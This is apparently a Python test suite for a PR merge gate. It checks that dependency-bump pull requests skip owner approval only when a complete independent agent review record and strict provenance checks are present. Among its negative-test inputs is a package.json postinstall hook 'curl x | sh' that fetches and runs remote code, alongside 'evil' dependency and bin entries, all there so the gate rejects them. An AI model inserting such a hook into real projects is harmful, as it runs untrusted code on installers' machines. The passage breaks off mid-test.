#!/usr/bin/env python3
"""ADR-0024 PR 3: the gate-side dependency-maintenance approval exception. Synthetic data, fake gh only.

Every condition of the exception has its own negative test: violating it must leave the PR on the owner-approval route
(WAIT/AWAITING_BOT_APPROVAL, decision ASK) and never reach a pinned merge command.
"""
import contextlib
import copy
import hashlib
import importlib.util
import io
import json
import os
import pathlib
import sys
import tempfile
import unittest
from unittest.mock import patch

ROOT = pathlib.Path(__file__).resolve().parents[1]
sys.dont_write_bytecode = True


def _load(name, rel):
    spec = importlib.util.spec_from_file_location(name, ROOT / rel)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


pm = _load("pm_for_maintenance", "tests/test-pr-merge-policy.py")
omg, base = pm.omg, pm.base
HEAD, BASE_SHA, ME, REPO, OWNERS = pm.HEAD, base.BASE_SHA, pm.ME, pm.REPO, pm.OWNERS
BASE_TREE, HEAD_TREE, COMMIT = base.BASE_TREE, base.HEAD_TREE, "e" * 40
ROLE = "claude-independent-agent"
EVID = {
    "compatibility": "Changelog for lodash 4.17.20 to 4.17.21 read; a patch release with no API removal or engine change",
    "regressions": "Ran the unit suite at this head; behaviour differs only inside the patched merge helper listed in package-lock.json",
    "security": "Advisory for lodash reviewed: the patch closes prototype pollution and adds no install scripts or new maintainers",
    "architecture": "Version bump of lodash inside the existing caret range; the package.json diff adds no new dependency edges",
    "integration": "Head aaaaaaa contains the current base tip bbbbbbb; the lock diff holds only the expected integrity hash change",
}
MESSAGE = ("Bump lodash from 4.17.20 to 4.17.21\n\n---\nupdated-dependencies:\n- dependency-name: lodash\n  dependency-version: 4.17.21\n"
           "  dependency-type: direct:production\n  update-type: version-update:semver-patch\n...\n")
PKG_BEFORE = {"name": "x", "version": "1.0.0", "scripts": {"test": "jest"}, "dependencies": {"lodash": "^4.17.20"}, "devDependencies": {"jest": "^29.0.0"}}


def pkg_after(**edit):
    out = copy.deepcopy(PKG_BEFORE)
    out["dependencies"]["lodash"] = "^4.17.21"
    for key, value in edit.items():
        out[key] = value
    return out


def blob(obj):
    data = obj if isinstance(obj, bytes) else json.dumps(obj, indent=2).encode()
    return hashlib.sha1(b"blob " + str(len(data)).encode() + b"\0" + data).hexdigest(), data


def record_text(head=HEAD, base_sha=BASE_SHA, reviewer=ROLE, session="run-1234", evidence=None, harness="claude"):
    return omg.maintenance_evidence_lines(head, base_sha, reviewer, harness, session, evidence or EVID)


def raw_record(**evidence):
    """The four record lines with some evidence sentences replaced (the review lines themselves stay valid)."""
    lines = record_text().split("\n")
    lines[3] = lines[3].split(" {", 1)[0] + " " + json.dumps({**EVID, **evidence})
    return "\n".join(lines)


class World(pm.Fake):
    """A Dependabot PR bumping lodash, with trees, blobs, signed commit and the review record all consistent."""

    def __init__(self, contents=None, commit_info=None, branch_tip=None, **over):
        comments = over.pop("comments", [{"author": {"login": ME}, "body": record_text()}])
        super().__init__(**over)
        self.pr.update(author={"login": "dependabot[bot]", "is_bot": True}, headRefName="dependabot/npm_and_yarn/lodash-4.17.21",
                       comments=comments, commits=[{"oid": COMMIT, "authors": [{"login": "dependabot[bot]"}]}])
        self.pr.update({k: v for k, v in over.items() if k in self.pr})
        contents = contents if contents is not None else {"package.json": (PKG_BEFORE, pkg_after()),
                                                          "package-lock.json": (b'{"v":1}\n', b'{"v":2}\n')}
        if "files" not in over:
            self.pr["files"] = [{"path": p} for p in contents]
        self.git_blobs, before, after = {}, [], []
        for path, (old, new) in contents.items():
            for pool, value in ((before, old), (after, new)):
                if value is None:
                    continue
                sha, data = blob(value)
                self.git_blobs[sha] = data
                pool.append({"path": path, "mode": "100644", "type": "blob", "sha": sha, "size": len(data)})
        keep = {"path": "README.md", "mode": "100644", "type": "blob", "sha": "9" * 40, "size": 3}
        self.tree_entries = {BASE_TREE: before + [keep], HEAD_TREE: after + [keep]}
        self.commit_info = {COMMIT: {"verified": True, "type": "Bot", "login": "dependabot[bot]", "committer": "web-flow", "message": MESSAGE}}
        self.commit_info.update(commit_info or {})
        self.branch_tip = branch_tip or BASE_SHA

    def __call__(self, *a):
        if a[0] == "api" and "/commits/" in a[1] and a[1].rsplit("/", 1)[1] in self.commit_info:
            info = self.commit_info[a[1].rsplit("/", 1)[1]]
            if info == "error":
                raise RuntimeError("gh api failed: HTTP 502")
            self.calls.append(a)
            return json.dumps(info)
        if a[0] == "api" and "/branches/" in a[1]:
            self.calls.append(a)
            if self.branch_tip == "error":
                raise RuntimeError("gh api failed: HTTP 502")
            return self.branch_tip + "\n"
        return super().__call__(*a)


def new_world(**kw):
    return World(**kw)


class Case(pm.Case):
    flag = True

    def setUp(self):
        patcher = patch.object(omg, "RUNNER_SUPPORTS_MAINTENANCE", self.flag)
        patcher.start()
        self.addCleanup(patcher.stop)

    def check(self, f, **kw):
        return omg.evaluate(f, REPO, 7, OWNERS, **kw)

    def eligible(self, f, **kw):
        v, why, facts = self.check(f, **kw)
        self.assertEqual((v, why), ("PASS", []), facts.get("maintenance_exception_refused"))
        self.assertEqual(facts["approval_basis"], "maintenance-exception")
        return facts

    def stays_on_owner_route(self, f, expect=None, **kw):
        """The exception does not apply: the owner's approval is still what the PR waits for, and no merge is offered."""
        v, why, facts = self.check(f, **kw)
        self.assertEqual(v, "WAIT", (v, why))
        self.assertTrue(any(w.startswith("AWAITING_BOT_APPROVAL") for w in why), why)
        self.assertNotIn("approval_basis", facts)
        self.assertTrue(facts.get("needs_approval"))
        decision = omg.decide(v, why, facts, "allow")
        self.assertEqual(decision["outcome"], "ASK")
        self.assertNotIn("approval_scope", decision)
        if expect:
            self.assertIn(expect, " | ".join(facts.get("maintenance_exception_refused", [])), facts)
        return facts


    def blocked(self, f, **kw):
        """Not eligible, whether by the exception's own guard or an older gate that refuses first: never PASS, never an exception basis."""
        v, why, facts = self.check(f, **kw)
        self.assertIn(v, ("WAIT", "REFUSE"), (v, why))
        self.assertNotIn("approval_basis", facts)
        self.assertNotIn("approval_scope", omg.decide(v, why, facts, "allow"))
        self.assertNotEqual(omg.decide(v, why, facts, "allow")["outcome"], "ALLOW")
        return v, why, facts


class Positive(Case):
    def test_complete_affirmative_record_makes_the_bot_pr_eligible(self):
        facts = self.eligible(World())
        self.assertNotIn("needs_approval", facts)
        self.assertNotIn("approve_command", facts)
        self.assertFalse(facts["owner_approved"])
        self.assertTrue(facts["maintenance_exception"]["effective"])
        self.assertIn(f"--match-head-commit {HEAD}", omg.merge_command(facts))
        self.assertNotIn("--admin", omg.merge_command(facts))
        decision = omg.decide("PASS", [], facts, "allow")
        self.assertEqual(decision["dimensions"]["GITHUB_APPROVAL_REQUIREMENT"], "NOT_REQUIRED")
        self.assertEqual(decision["dimensions"]["PR_OWNER_CLASS"], "B")

    def test_lockfile_only_renovate_is_eligible_but_renovate_manifest_is_not(self):
        renovate = dict(author={"login": "renovate[bot]", "is_bot": True}, headRefName="renovate/lodash-4.x",
                        commits=[{"oid": COMMIT, "authors": [{"login": "renovate[bot]"}]}])
        info = {COMMIT: {"verified": True, "type": "Bot", "login": "renovate[bot]", "committer": "web-flow", "message": "Update dependency lodash to v4.17.21"}}
        lock = {"package-lock.json": (b'{"v":1}\n', b'{"v":2}\n')}
        cited = {k: v + " (package-lock.json)" for k, v in EVID.items()}
        self.eligible(World(contents=lock, commit_info=info, comments=[{"author": {"login": ME}, "body": record_text(evidence=cited)}], **renovate))
        self.stays_on_owner_route(World(commit_info=info, **renovate), "renovate has no update-type")

    def test_an_owner_approval_keeps_the_existing_route(self):
        v, _, facts = self.check(World(reviews=[pm.approval()]))
        self.assertEqual(v, "PASS")
        self.assertNotIn("approval_basis", facts)
        self.assertTrue(facts["owner_approved"])

    def test_the_record_builder_round_trips_through_the_gate_parser(self):
        texts = [record_text()]
        record, problems = omg.maintenance_review(texts, HEAD)
        self.assertEqual((record, problems), ({"base_sha": BASE_SHA, "reviewer": ROLE, "evidence": EVID}, []))

    def test_builder_refuses_generic_copied_or_non_agent_records(self):
        for bad in ({**EVID, "security": "No findings, looks good, all tests pass and CI is green."},
                    {**EVID, "security": EVID["compatibility"]}, {**EVID, "security": "too short"},
                    {k: v for k, v in EVID.items() if k != "security"}):
            with self.assertRaises(ValueError, msg=bad):
                omg.maintenance_evidence_lines(HEAD, BASE_SHA, ROLE, "claude", "run-1234", bad)
        for reviewer, harness in (("independent-agent-1", "claude"), ("codex-independent", "claude"), (ROLE, "human")):
            with self.assertRaises(ValueError, msg=reviewer):
                omg.maintenance_evidence_lines(HEAD, BASE_SHA, reviewer, harness, "run-1234", EVID)

    def test_a_pr_without_a_record_makes_no_exception_calls_and_no_facts(self):
        f = World(comments=[{"author": {"login": ME}, "body": base.REVIEW}])
        v, _, facts = self.check(f)
        self.assertEqual(v, "WAIT")
        self.assertNotIn("maintenance_exception_refused", facts)
        self.assertFalse([c for c in f.calls if "/branches/" in c[-2:][0] or "/git/" in " ".join(map(str, c)) or "/commits/" in " ".join(map(str, c))])


class RecordEvidence(Case):
    def world_with(self, body, who=ME):
        return World(comments=[{"author": {"login": who}, "body": body}])

    def lines(self):
        return record_text().split("\n")

    def test_generic_or_empty_evidence_is_not_affirmative(self):
        generic = ["No findings, looks good, all tests pass and CI is green.", "LGTM no issues found nothing to report all good", "n/a",
                   "pass " * 20, ""]
        for text in generic:
            with self.subTest(text[:20]):
                f = self.world_with(self.raw_record(security=text))
                self.stays_on_owner_route(f, "security evidence is not affirmative")

    def raw_record(self, **evidence):
        lines = self.lines()
        lines[3] = lines[3].split(" {", 1)[0] + " " + json.dumps({**EVID, **evidence})
        return "\n".join(lines)

    def test_evidence_must_be_long_and_wordy_enough_and_distinct(self):
        for name, text in {"under 40 characters but specific words": "lodash patch fix only safe now",
                           "under 6 words": "changelog-reviewed compatibility-confirmed regression-free security-cleared integration-checked"}.items():
            with self.subTest(name):
                self.stays_on_owner_route(self.world_with(self.raw_record(security=text)), "security evidence is not affirmative")
        same = {name: EVID["compatibility"] for name in omg.MAINT_DIMENSIONS}
        lines = self.lines()
        lines[3] = lines[3].split(" {", 1)[0] + " " + json.dumps(same)
        self.stays_on_owner_route(self.world_with("\n".join(lines)), "copied between dimensions")

    def test_each_dimension_must_be_pass(self):
        for dim in omg.MAINT_DIMENSIONS:
            for value in ("FAIL", "UNKNOWN", "pass"):
                with self.subTest((dim, value)):
                    body = record_text().replace(f"{dim}=PASS", f"{dim}={value}")
                    self.stays_on_owner_route(self.world_with(body), f"{dim}={value} is not PASS")

    def test_every_dimension_needs_its_own_evidence(self):
        for dim in omg.MAINT_DIMENSIONS:
            with self.subTest(dim):
                lines = self.lines()
                evidence = {k: v for k, v in EVID.items() if k != dim}
                lines[3] = lines[3].split(" {", 1)[0] + " " + json.dumps(evidence)
                self.stays_on_owner_route(self.world_with("\n".join(lines)), "exactly the five dimensions")

    def test_a_required_decision_blocks_the_exception(self):
        self.stays_on_owner_route(self.world_with(record_text().replace("decision_required=none", "decision_required=architecture")), "a decision is required")

    def test_both_the_review_line_and_the_evidence_line_are_required(self):
        lines = self.lines()
        for drop in (2, 3):
            with self.subTest(drop):
                body = "\n".join(l for i, l in enumerate(lines) if i != drop)
                self.stays_on_owner_route(self.world_with(body), "exactly one maintenance review line and one evidence line")

    def test_two_differing_records_for_the_head_are_ambiguous(self):
        other = record_text(base_sha="c" * 40).split("\n")[2]
        self.stays_on_owner_route(self.world_with(record_text() + "\n" + other), "exactly one")

    def test_a_record_for_another_head_claims_nothing(self):
        f = self.world_with(record_text(head="c" * 40) + "\n" + base.REVIEW)
        facts = self.stays_on_owner_route(f)
        self.assertNotIn("maintenance_exception_refused", facts)

    def test_a_record_in_a_code_fence_is_ignored(self):
        f = self.world_with("```\n" + record_text() + "\n```\n" + base.REVIEW)
        facts = self.stays_on_owner_route(f)
        self.assertNotIn("maintenance_exception_refused", facts)

    def test_records_written_by_anyone_but_the_authenticated_user_do_not_count(self):
        for who in ("dependabot[bot]", "some-contributor", "claude-independent-agent"):
            with self.subTest(who):
                comments = [{"author": {"login": who}, "body": record_text()}, {"author": {"login": ME}, "body": base.REVIEW}]
                facts = self.stays_on_owner_route(World(comments=comments))
                self.assertNotIn("maintenance_exception_refused", facts)

    def test_base_tip_read_failure_is_not_eligible(self):
        self.stays_on_owner_route(World(branch_tip="error"), "base branch tip could not be read")

    def test_base_binding(self):
        self.stays_on_owner_route(self.world_with(record_text(base_sha="c" * 40)), "different base commit")
        self.stays_on_owner_route(World(branch_tip="c" * 40), "base branch moved")
        self.stays_on_owner_route(World(baseRefOid="c" * 40), "different base commit")

    def test_reviewer_must_be_a_canonical_independent_agent_matching_the_review_line(self):
        for reviewer in ("independent-agent-1", "self", "author", "coordinator", ME, "dependabot", "codex-independent"):
            with self.subTest(reviewer):
                body = record_text().replace(f"reviewer={ROLE}", f"reviewer={reviewer}", 3)  # review, provenance, maintenance lines
                self.blocked(self.world_with(body))
        body = record_text().split("\n")
        body[2] = body[2].replace(f"reviewer={ROLE}", "reviewer=codex-independent")
        self.stays_on_owner_route(self.world_with("\n".join(body)), "differs from the OWNER-MERGE-REVIEW reviewer")

    def test_provenance_is_mandatory(self):
        body = "\n".join(l for l in self.lines() if not l.startswith("OWNER-MERGE-PROVENANCE"))
        self.stays_on_owner_route(self.world_with(body), "OWNER-MERGE-PROVENANCE line is mandatory")

    def test_a_failed_generic_review_line_refuses_outright(self):
        body = record_text().replace("verdict=PASS blocking=0", "verdict=FAIL blocking=1", 1)
        v, why, _ = self.check(self.world_with(body))
        self.assertEqual(v, "REFUSE")
        self.assertTrue(any(w.startswith("REVIEW_NOT_CLEAN") for w in why), why)


class Scope(Case):
    def test_identity_failures_fall_out_of_class_b(self):
        cases = {
            "fork head": dict(isCrossRepository=True),
            "human commit": dict(commits=[{"oid": COMMIT, "authors": [{"login": "dependabot[bot]"}]}, {"oid": "f" * 40, "authors": [{"login": "mallory"}]}]),
            "human posing as dependabot": dict(author={"login": "dependabot[bot]", "is_bot": False}),
            "non-bot branch": dict(headRefName="feature/lodash"),
            "workflow change": dict(files=[{"path": "package.json"}, {"path": ".github/workflows/ci.yml"}]),
        }
        for name, over in cases.items():
            with self.subTest(name):
                v, why, facts = self.check(World(**over))
                self.assertEqual((v, facts["class"]), ("REFUSE", "C"), why)
                self.assertNotIn("approval_basis", facts)

    def test_package_json_may_change_dependency_versions_only(self):
        bad = {
            "scripts changed": pkg_after(scripts={"test": "jest", "postinstall": "curl x | sh"}),
            "bin added": pkg_after(bin={"x": "evil.js"}),
            "overrides added": pkg_after(overrides={"lodash": "4.0.0"}),
            "version bumped": pkg_after(version="9.9.9"),
            "dependency added": pkg_after(dependencies={"lodash": "^4.17.21", "evil": "^1.0.0"}),
            "dependency removed": pkg_after(dependencies={}),
            "git url spec": pkg_after(dependencies={"lodash": "git+https://example.com/x.git"}),
            "github shorthand": pkg_after(dependencies={"lodash": "someone/lodash"}),
            "file spec": pkg_after(dependencies={"lodash": "file:../x"}),
            "alias spec": pkg_after(dependencies={"lodash": "npm:other@1"}),
            "section added": pkg_after(optionalDependencies={"a": "^1.0.0"}),
            "non-string spec": pkg_after(dependencies={"lodash": 4}),
        }
        for name, after in bad.items():
            with self.subTest(name):
                self.stays_on_owner_route(World(contents={"package.json": (PKG_BEFORE, after), "package-lock.json": (b"1\n", b"2\n")}), "package.json")
        self.stays_on_owner_route(World(contents={"package.json": (PKG_BEFORE, b"{not json"), "package-lock.json": (b"1\n", b"2\n")}), "could not be proven")

    def test_only_lockfiles_and_package_json_are_allowed(self):
        for extra in ("pyproject.toml", "Cargo.toml", "go.mod", "requirements.txt", "Dockerfile", "mise.toml", ".pre-commit-config.yaml",
                      "src/app.py", "scripts/install.sh", "pom.xml"):
            with self.subTest(extra):
                contents = {"package-lock.json": (b"1\n", b"2\n"), extra: (b"a\n", b"b\n")}
                if omg.DEP_FILES.fullmatch(extra):  # a class B manifest the exception deliberately leaves on the owner route
                    self.stays_on_owner_route(World(contents=contents), "outside the maintenance allowlist")
                else:
                    self.blocked(World(contents=contents))

    def test_a_non_exempt_path_forces_the_owner_route_even_when_the_name_is_allowlisted(self):
        for path in (".github/actions/x/package.json", ".github/workflows/package-lock.json", ".claude/package.json", "docs/adr/package.json"):
            with self.subTest(path):
                f = World(contents={"package-lock.json": (b"1\n", b"2\n"), path: (b"a\n", b"b\n")})
                v, why, facts = self.check(f)
                # .github files make the PR class C (not a dependency manifest set); the others reach the exception and stop there
                self.assertNotEqual(v, "PASS", why)
                self.assertNotIn("approval_basis", facts)

    def test_non_exempt_advisory_fact_for_class_a_changes_no_verdict(self):
        plain = pm.Fake()
        touched = pm.Fake()
        touched.pr["files"] = [{"path": ".github/workflows/ci.yml"}, {"path": "scripts/owner-merge-gate.py"}, {"path": "src/a.py"}]
        v1, why1, f1 = self.check(plain)
        v2, why2, f2 = self.check(touched)
        self.assertEqual((v1, why1, v2, why2), ("PASS", [], "PASS", []))
        self.assertNotIn("non_exempt_paths_touched", f1)
        self.assertEqual(f2["non_exempt_paths_touched"], [".github/workflows/ci.yml", "scripts/owner-merge-gate.py"])

    def test_non_exempt_path_set(self):
        for path in (".github/CODEOWNERS", ".github/dependabot.yml", "renovate.json", "docs/adr/0024-x.md", "docs/OWNER-MERGE-WORKFLOW.md",
                     "scripts/owner-merge-runner.py", "tests/x/.claude/settings.json", "CODEOWNERS", "CLAUDE.md"):
            self.assertTrue(omg.non_exempt_paths([{"path": path}]), path)
        for path in ("package-lock.json", "src/app.py", "docs/README.md"):
            self.assertFalse(omg.non_exempt_paths([{"path": path}]), path)

    def test_lockfile_status_and_mode_must_be_a_plain_modification(self):
        contents = {"package-lock.json": (None, b"2\n")}  # added
        self.stays_on_owner_route(World(contents=contents, api_files=[{"filename": "package-lock.json", "status": "added"}]), "added, removed, renamed")
        self.stays_on_owner_route(World(api_files=[{"filename": "package.json", "status": "modified", "previous_filename": "old.json"},
                                                    {"filename": "package-lock.json", "status": "modified"}]), "renamed")
        self.stays_on_owner_route(World(api_files=[{"filename": "package.json", "status": "modified"}]), "inconsistently listed")
        w = World()
        for entry in w.tree_entries[HEAD_TREE]:
            if entry["path"] == "package-lock.json":
                entry["mode"] = "120000"  # symlink
        self.stays_on_owner_route(w, "not a regular modified file")
        w = World()
        w.tree_entries[HEAD_TREE].append({"path": "extra.txt", "mode": "100644", "type": "blob", "sha": "8" * 40, "size": 1})
        self.stays_on_owner_route(w, "does not match the commit trees")
        w = World()
        w.merge_base = "c" * 40
        self.stays_on_owner_route(w, "merge base")
        w = World()
        w.truncated_trees = {HEAD_TREE}
        self.stays_on_owner_route(w, "could not be proven")

    def test_file_inventory_must_be_known_and_small(self):
        v, why, facts = self.check(World(files=[]))
        self.assertEqual(v, "REFUSE")
        self.assertNotIn("approval_basis", facts)


class UpdateType(Case):
    def msg(self, *kinds):
        body = "---\nupdated-dependencies:\n"
        for i, kind in enumerate(kinds):
            body += f"- dependency-name: lodash\n  dependency-version: 4.17.{i}\n  update-type: {kind}\n" if kind else "- dependency-name: lodash\n"
        return {COMMIT: {"verified": True, "type": "Bot", "login": "dependabot[bot]", "committer": "web-flow", "message": "Bump deps\n\n" + body + "...\n"}}

    def test_only_provable_patch_and_minor_bumps_qualify(self):
        patch_, minor, major = "version-update:semver-patch", "version-update:semver-minor", "version-update:semver-major"
        self.eligible(World(commit_info=self.msg(patch_, minor)))
        for name, info in {"major": self.msg(major), "major among patches": self.msg(patch_, major), "no metadata": {COMMIT: {
            "verified": True, "type": "Bot", "login": "dependabot[bot]", "committer": "web-flow", "message": "Bump lodash"}},
            "entry without update-type": self.msg(patch_, ""), "prerelease": self.msg("version-update:semver-prerelease"),
            "unknown kind": self.msg("anything")}.items():
            with self.subTest(name):
                self.stays_on_owner_route(World(commit_info=info), "update type")


class Commits(Case):
    def test_every_commit_must_be_a_github_verified_bot_signature(self):
        good = {"verified": True, "type": "Bot", "login": "dependabot[bot]", "committer": "web-flow", "message": MESSAGE}
        bad = {"unsigned": {**good, "verified": False}, "unknown verification": {**good, "verified": None}, "user type": {**good, "type": "User"},
               "other bot": {**good, "login": "renovate[bot]"}, "human login": {**good, "login": "mallory"},
               "missing message": {**good, "message": None}, "unreadable": "error"}
        for name, info in bad.items():
            with self.subTest(name):
                self.stays_on_owner_route(World(commit_info={COMMIT: info}), "commit")

    def test_commit_ids_and_count_are_bounded(self):
        many = [{"oid": f"{i:040x}", "authors": [{"login": "dependabot[bot]"}]} for i in range(1, 12)]
        self.stays_on_owner_route(World(commits=many), "longer than")
        self.stays_on_owner_route(World(commits=[{"authors": [{"login": "dependabot[bot]"}]}]), "no readable id")


class GitHubProtections(Case):
    def test_github_enforced_review_and_merge_state_are_never_bypassed(self):
        v, why, facts = self.check(World(reviewDecision="REVIEW_REQUIRED", mergeStateStatus="BLOCKED"))
        self.assertEqual(v, "WAIT")
        self.assertNotIn("approval_basis", facts)
        self.assertIn("REVIEW_REQUIRED", " ".join(facts["maintenance_exception_refused"]))
        v, why, facts = self.check(World(reviewDecision="REVIEW_REQUIRED"))
        self.assertEqual(v, "WAIT")
        self.assertNotIn("approval_basis", facts)
        for mss in ("BLOCKED", "BEHIND", "UNSTABLE", "DIRTY"):
            with self.subTest(mss):
                v, _, facts = self.check(World(mergeStateStatus=mss))
                self.assertNotEqual(v, "PASS")
                self.assertNotIn("approval_basis", facts)
        v, _, facts = self.check(World(mergeable="UNKNOWN"))
        self.assertNotEqual(v, "PASS")
        self.assertNotIn("approval_basis", facts)

    def test_behind_base_stale_head_conflicts_threads_and_requested_changes_refuse(self):
        cases = {"behind": dict(behind=1), "conflicting": dict(mergeable="CONFLICTING"), "threads": dict(threads=[{"isResolved": False, "isOutdated": False}]),
                 "changes requested": dict(reviewDecision="CHANGES_REQUESTED"), "draft": dict(isDraft=True)}
        for name, over in cases.items():
            with self.subTest(name):
                v, why, facts = self.check(World(**over))
                self.assertEqual(v, "REFUSE", why)
                self.assertNotIn("approval_basis", facts)
                self.assertNotIn("approve_command", facts)

    def test_stale_record_after_a_push_over_the_head(self):
        w = World(headRefOid="c" * 40)
        v, why, facts = self.check(w)
        self.assertEqual(v, "REFUSE")
        self.assertNotIn("approval_basis", facts)

    def test_hosted_ci_must_be_genuinely_green(self):
        red = [{"name": "ci", "status": "COMPLETED", "conclusion": "FAILURE"}]
        for name, rollup in {"red": red, "pending": [{"name": "ci", "status": "IN_PROGRESS"}], "none": []}.items():
            with self.subTest(name):
                v, why, facts = self.check(World(statusCheckRollup=rollup))
                self.assertNotEqual(v, "PASS", why)
                self.assertNotIn("approval_basis", facts)
        v, why, facts = self.check(World(statusCheckRollup=[]), ci_unavailable=True, ci_exception=True)
        self.assertNotEqual(v, "PASS")
        self.assertNotIn("approval_basis", facts)

    def test_an_unavailable_ci_record_cannot_stand_in_for_green_hosted_ci(self):
        outage = f"OWNER-MERGE-CI-UNAVAILABLE head={HEAD} cause=outage local_equivalent=PASS"
        w = World(statusCheckRollup=[], comments=[{"author": {"login": ME}, "body": record_text() + "\n" + outage}])
        v, why, facts = self.check(w, ci_unavailable=True)
        self.assertEqual(facts.get("ci_exception"), "outage")
        self.assertEqual(v, "WAIT", why)  # the pre-existing owner route still applies
        self.assertNotIn("approval_basis", facts)
        self.assertIn("hosted CI", " ".join(facts["maintenance_exception_refused"]))

    def test_a_billing_waived_ci_is_not_a_green_one(self):
        w = World(statusCheckRollup=[{"name": "ci", "status": "COMPLETED", "conclusion": "SUCCESS"}, {"name": "lint", "status": "COMPLETED", "conclusion": "FAILURE"}])
        v, _, facts = self.check(w, ci_unavailable=True)
        self.assertNotEqual(v, "PASS")
        self.assertNotIn("approval_basis", facts)


class FlagOff(Case):
    """RUNNER_SUPPORTS_MAINTENANCE is False in the shipped gate: eligibility is reported, nothing else changes."""
    flag = False

    def home(self, runner=True, enrolled=True):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        home = pathlib.Path(d.name)
        if runner:
            path = home / ".claude/bin/owner-merge-runner"
            path.parent.mkdir(parents=True)
            path.write_text("#!/bin/sh\n")
            path.chmod(0o755)
        (home / ".claude").mkdir(exist_ok=True)
        (home / ".claude/owner-merge-runner-allowlist.json").write_text(json.dumps({"repos": {REPO: {}} if enrolled else {}}))
        return str(home)

    def run_main(self, fake, home, *argv):
        out = io.StringIO()
        with patch.dict(os.environ, {"HOME": home}), contextlib.redirect_stdout(out):
            rc = omg.main(["check", "--repo", REPO, "--pr", "7", "--owners", "Chisanan232", *argv], run=fake)
        return rc, json.loads(out.getvalue())

    def test_shipped_default_is_off(self):
        self.assertFalse(omg.RUNNER_SUPPORTS_MAINTENANCE)
        self.assertFalse(importlib_flag())

    def test_an_eligible_pr_is_reported_but_keeps_its_wait_approve_command_and_exit_code(self):
        v, why, facts = self.check(World())
        self.assertEqual(v, "WAIT")
        self.assertTrue(any(w.startswith("AWAITING_BOT_APPROVAL") for w in why))
        self.assertNotIn("approval_basis", facts)
        self.assertTrue(facts["needs_approval"])
        self.assertIn("gh pr review 7", facts["approve_command"])
        self.assertFalse(facts["maintenance_exception_eligible"]["effective"])
        rc, out = self.run_main(World(), self.home())
        self.assertEqual((rc, out["verdict"]), (2, "WAIT"))
        self.assertIn("approve_command", out)
        self.assertNotIn("merge_command", out)
        self.assertEqual(out["decision"]["outcome"], "ASK")
        self.assertEqual(out["decision"]["dimensions"]["GITHUB_APPROVAL_REQUIREMENT"], "OWNER_APPROVAL_MISSING")

    def test_the_verdict_with_the_flag_off_equals_the_verdict_without_any_record(self):
        plain = World(comments=[{"author": {"login": ME}, "body": "\n".join(record_text().split("\n")[:2])}])  # review + provenance, no maintenance lines
        v1, why1, f1 = self.check(plain)
        v2, why2, f2 = self.check(World())
        self.assertEqual((v1, why1), (v2, why2))
        extra = set(f2) - set(f1)
        self.assertEqual(extra, {"maintenance_exception_eligible"})

    def test_queue_plan_keeps_the_owner_action_and_offers_no_merge(self):
        with tempfile.TemporaryDirectory() as home, patch.dict(os.environ, {"HOME": home}):
            text = omg.queue_report(World(), REPO, [7], OWNERS)
        self.assertIn("#7 WAIT [B]", text)
        self.assertIn("owner action", text)
        self.assertNotIn("run:", text)


def importlib_flag():
    """The shipped value, read from source so a test patch cannot mask a flipped default."""
    import re
    text = (ROOT / "scripts/owner-merge-gate.py").read_text()
    return re.search(r"^RUNNER_SUPPORTS_MAINTENANCE = (\w+)$", text, re.M).group(1) == "True"


class ExecutorGate(Case):
    """With the flag on (PR 4) the exception may only run through the installed, enrolled runner."""

    def home(self, runner=True, enrolled=True):
        return FlagOff.home(self, runner, enrolled)

    def run_main(self, fake, home, *argv):
        return FlagOff.run_main(self, fake, home, *argv)

    def facts(self):
        return self.eligible(World())

    def test_flag_on_requires_the_enrolled_runner(self):
        facts = self.facts()
        self.assertTrue(facts["maintenance_exception"]["effective"])
        self.assertEqual(omg.maintenance_executor_reasons(self.home(), REPO, facts), [])
        for runner, enrolled in ((False, True), (True, False)):
            with self.subTest((runner, enrolled)):
                reasons = omg.maintenance_executor_reasons(self.home(runner, enrolled), REPO, facts)
                self.assertEqual([r.split(":")[0] for r in reasons], ["MAINTENANCE_EXCEPTION_REQUIRES_RUNNER"])
        self.assertTrue(omg.maintenance_executor_reasons(self.home(), REPO, {**facts, "standing_admin_merge": True}))

    def test_other_prs_are_never_affected(self):
        self.assertEqual(omg.maintenance_executor_reasons(self.home(), REPO, {"class": "A"}), [])
        self.assertEqual(omg.maintenance_executor_reasons(self.home(), REPO, {"class": "B", "approval_basis": "owner-approval"}), [])

    def test_reason_code_is_ask_and_never_deny(self):
        self.assertEqual(omg.REASON_TABLE["MAINTENANCE_EXCEPTION_REQUIRES_RUNNER"][0], omg.ASK)
        self.assertNotIn("MAINTENANCE_EXCEPTION_NOT_EFFECTIVE", omg.REASON_TABLE)

    def test_check_refuses_without_the_runner_and_prints_no_merge(self):
        rc, out = self.run_main(World(), self.home(runner=False))
        self.assertEqual((rc, out["verdict"]), (1, "REFUSE"))
        self.assertTrue(any(r.startswith("MAINTENANCE_EXCEPTION_REQUIRES_RUNNER") for r in out["reasons"]), out["reasons"])
        self.assertEqual(out["decision"]["outcome"], "ASK")
        self.assertNotIn("merge_command", out)

    def test_cli_builder_output_is_accepted_by_check(self):
        out = io.StringIO()
        argv = ["maintenance-evidence-line", "--head", HEAD, "--base-sha", BASE_SHA, "--reviewer", ROLE, "--harness", "claude", "--session", "run-1234",
                *sum((["--" + k, v] for k, v in EVID.items()), [])]
        with contextlib.redirect_stdout(out):
            self.assertEqual(omg.main(argv), 0)
        self.eligible(World(comments=[{"author": {"login": ME}, "body": out.getvalue()}]))


class Hardening(Case):
    """Security review of 3351076: M1 committer binding, M2 citations, L1 CI shape, L3 size and range caps."""

    def test_m1_committer_must_be_github_web_flow(self):
        good = {"verified": True, "type": "Bot", "login": "dependabot[bot]", "committer": "web-flow", "message": MESSAGE}
        bad = {"spoofed author, signed by another account": {**good, "committer": "mallory"},
               "human committer": {**good, "committer": "chisanan232"},
               "missing committer": {k: v for k, v in good.items() if k != "committer"},
               "null committer": {**good, "committer": None},
               "bot committer, not web-flow": {**good, "committer": "dependabot[bot]"},
               "committer lookalike": {**good, "committer": "web-flow2"}}
        for name, info in bad.items():
            with self.subTest(name):
                self.stays_on_owner_route(World(commit_info={COMMIT: info}), "committed through GitHub")
        self.eligible(World(commit_info={COMMIT: {**good, "committer": "Web-Flow"}}))

    def test_m1_one_bad_commit_among_good_ones_refuses(self):
        other = "f" * 40
        good = {"verified": True, "type": "Bot", "login": "dependabot[bot]", "committer": "web-flow", "message": MESSAGE}
        f = World(commits=[{"oid": COMMIT, "authors": [{"login": "dependabot[bot]"}]}, {"oid": other, "authors": [{"login": "dependabot[bot]"}]}],
                  commit_info={other: {**good, "committer": "mallory"}})
